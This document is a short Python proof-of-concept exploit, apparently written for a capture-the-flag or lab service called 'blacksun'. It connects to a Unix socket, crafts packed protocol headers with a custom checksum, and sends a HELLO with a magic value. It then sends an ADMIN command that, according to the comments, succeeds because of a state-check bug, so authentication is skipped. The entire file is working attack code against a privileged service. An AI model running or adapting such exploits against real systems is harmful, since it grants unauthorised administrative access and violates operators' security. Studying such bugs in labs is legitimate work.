#!/usr/bin/env python3
import socket, struct

SOCK = "/run/blacksun/blacksun.sock"
MAGIC_HELLO = 0xDEAD
PROTOCOL_VER = 1
STATE_INIT, STATE_AUTH, STATE_ADMIN = 0, 1, 2
CMD_HELLO, CMD_AUTH, CMD_ADMIN, CMD_QUIT = 0, 1, 2, 3

def chksum(buf: bytes) -> int:
    acc = 0
    for i, b in enumerate(buf):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF

def hdr(state, cmd, payload):
    # bitfields packed LE within 1 byte:  version:3 | state:2 | cmd:3
    first = (PROTOCOL_VER & 0x7) | ((state & 0x3) << 3) | ((cmd & 0x7) << 5)
    length = len(payload)
    cs = chksum(payload) if length else 0
    return bytes([first]) + struct.pack("<IH", length, cs) + b"\x00"  # pad to 8B

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)
# 1) HELLO with magic 0xDEAD -> sets server state to AUTH
p1 = struct.pack("<H", MAGIC_HELLO)
s.sendall(hdr(STATE_INIT, CMD_HELLO, p1) + p1)
print("HELLO ->", s.recv(64))

# 2) ADMIN — thanks to the bug, only requires state>=AUTH (which HELLO already set)
s.sendall(hdr(STATE_AUTH, CMD_ADMIN, b"") )
data = s.recv(256)
print("ADMIN ->", data.decode(errors="replace"))
s.close()
